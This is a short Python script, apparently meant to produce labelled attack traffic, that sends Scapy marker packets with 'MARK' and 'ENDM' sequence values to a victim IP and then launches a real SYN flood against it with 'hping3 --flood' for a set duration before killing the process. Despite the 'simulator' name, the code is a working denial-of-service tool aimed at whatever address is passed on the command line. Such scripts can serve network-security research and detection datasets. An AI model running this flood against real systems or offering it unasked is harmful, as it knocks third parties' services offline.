from scapy.all import send, IP, TCP
import datetime
from os import system
from time import sleep

def send_marker(marker_type, victim_ip):
    marker_packet = IP(dst=victim_ip)/TCP(
        dport=9999,  # Special port for markers
        flags="E",  # Flags ECN-Echo (not common)
        seq=0x4D41524B if marker_type == "start" else 0x454E444D  # "MARK" o "ENDM" en hex
    )
    send(marker_packet, verbose=0)

def attack_simulator(victim_ip, type_attack="syn_flood", duration=60):
    # Send start marker of the attack
    send_marker("start", victim_ip)
    start_time = datetime.datetime.now(datetime.timezone.utc).isoformat()

    # Run the attack
    if type_attack == "syn_flood":
        system(f"hping3 -S -p 80 --flood {victim_ip} &")
    else:
        raise Exception("The selected type attack is not correct")
    
    # Wait for the duration of the attack
    sleep(duration)
    
    # Stop attck and send end marker of the attck
    if type_attack == "syn_flood":
        system("pkill hping3")
    send_marker("end", victim_ip)
    end_time = datetime.datetime.now(datetime.timezone.utc).isoformat()
    
    return start_time, end_time

if __name__ == "__main__":
    import argparse

    parser = argparse.ArgumentParser(description="Simulate a network attack.")
    parser.add_argument("victim_ip", help="IP address of the victim")
    parser.add_argument("--type", default="syn_flood", help="Type of attack (default: syn_flood)")
    parser.add_argument("--duration", type=int, default=60, help="Duration of the attack in seconds (default: 60)")

    args = parser.parse_args()

    start, end = attack_simulator(args.victim_ip, args.type, args.duration)
    print(f"Attack started at: {start}")
    print(f"Attack ended at: {end}")
